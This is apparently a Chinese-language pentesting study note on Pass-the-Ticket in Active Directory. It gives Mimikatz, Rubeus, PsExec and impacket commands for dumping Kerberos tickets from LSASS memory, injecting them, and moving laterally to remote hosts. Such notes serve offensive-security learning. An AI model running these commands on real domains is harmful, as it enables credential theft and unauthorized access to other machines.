# 💥 Pass the Ticket 橫向移動 (pass-the-ticket)

本文件說明在 Windows/Active Directory 環境中，利用記憶體中導出的 Kerberos 票據（TGT 或 TGS）注入當前登入工作階段，實現跨主機存取與橫向移動的原理與實務技巧。

---

## 🔍 漏洞成因與原理

Kerberos 協定使用「票據 (Tickets)」來證明客戶端的身分與權限。當使用者登入或存取網路服務後，Kerberos 票據（如 `.kirbi` 格式）會被暫存在 Windows 的 **區域安全性授權子系統服務 (LSASS, lsass.exe)** 記憶體快取中。

若攻擊者具備目標機器的管理員權限，可直接將記憶體中的所有有效票據匯出至硬碟。攻擊者無須知道原帳號的明文密碼或 NTLM Hash，只需將導出的票據注入（Pass the Ticket, PtT）到任意攻擊者控制的主機工作階段中，即可繼承該票據所屬使用者的所有網域存取特權。

---

## 🛠️ 常見利用與繞過技巧

### 1. 票據導出 (Ticket Export)
使用 Mimikatz 或 Rubeus 將記憶體中的 Kerberos 票據導出為 `.kirbi` 檔案：
```powershell
# Mimikatz 導出當前記憶體內所有使用者票據
privilege::debug
sekurlsa::tickets /export
```

### 2. 票據注入利用 (Pass the Ticket)

*   **Mimikatz 注入**：
    ```powershell
    # 將指定的 .kirbi 票據載入至目前工作階段
    kerberos::ptt "C:\Users\Public\ticket.kirbi"
    ```

*   **Rubeus 注入**：
    ```powershell
    # 注入指定票據檔案
    .\Rubeus.exe ptt /ticket:ticket.kirbi

    # 或是直接以 Base64 字串形式注入
    .\Rubeus.exe ptt /ticket:<BASE64_TICKET_STRING>
    ```

### 3. 驗證與橫向移動
注入成功後，檢查記憶體中的 Kerberos 票據：
```cmd
:: 檢查票據快取
klist

:: 使用 FQDN (完整主機名稱) 進行遠端存取與橫向移動
dir \\files04.corp.com\c$
.\PsExec.exe \\files04.corp.com cmd
```
> [!IMPORTANT]
> 進行 Kerberos 存取時，目標機器必須使用 **主機名稱 (Hostname 或 FQDN)** 而非 IP 位址；若使用 IP 位址存取，Windows 會強制降級為 NTLM 驗證而導致 Kerberos 票據失效。

### 4. Linux 攻擊機利用 (ccache)
若要在 Linux 端（如 Kali）使用 Windows 導出的 `.kirbi` 票據：
```bash
# 1. 使用 impacket-ticketConverter 將 .kirbi 轉為 Linux 的 .ccache 格式
impacket-ticketConverter ticket.kirbi ticket.ccache

# 2. 設定環境變數並利用
export KRB5CCNAME=ticket.ccache
impacket-psexec -k -no-pass corp.com/Administrator@files04.corp.com
```

---

# 實戰關聯
*   **靶機應用實例**：
    *   [[Windows Active Directory 橫向移動]]（從已攻陷主機導出高權限使用者之 Kerberos 票據後，利用 Rubeus 與 Mimikatz 的 `ptt` 功能注入當前工作階段，成功避開 NTLM 密碼驗證存取受保護的網域共享與遠端主機）。
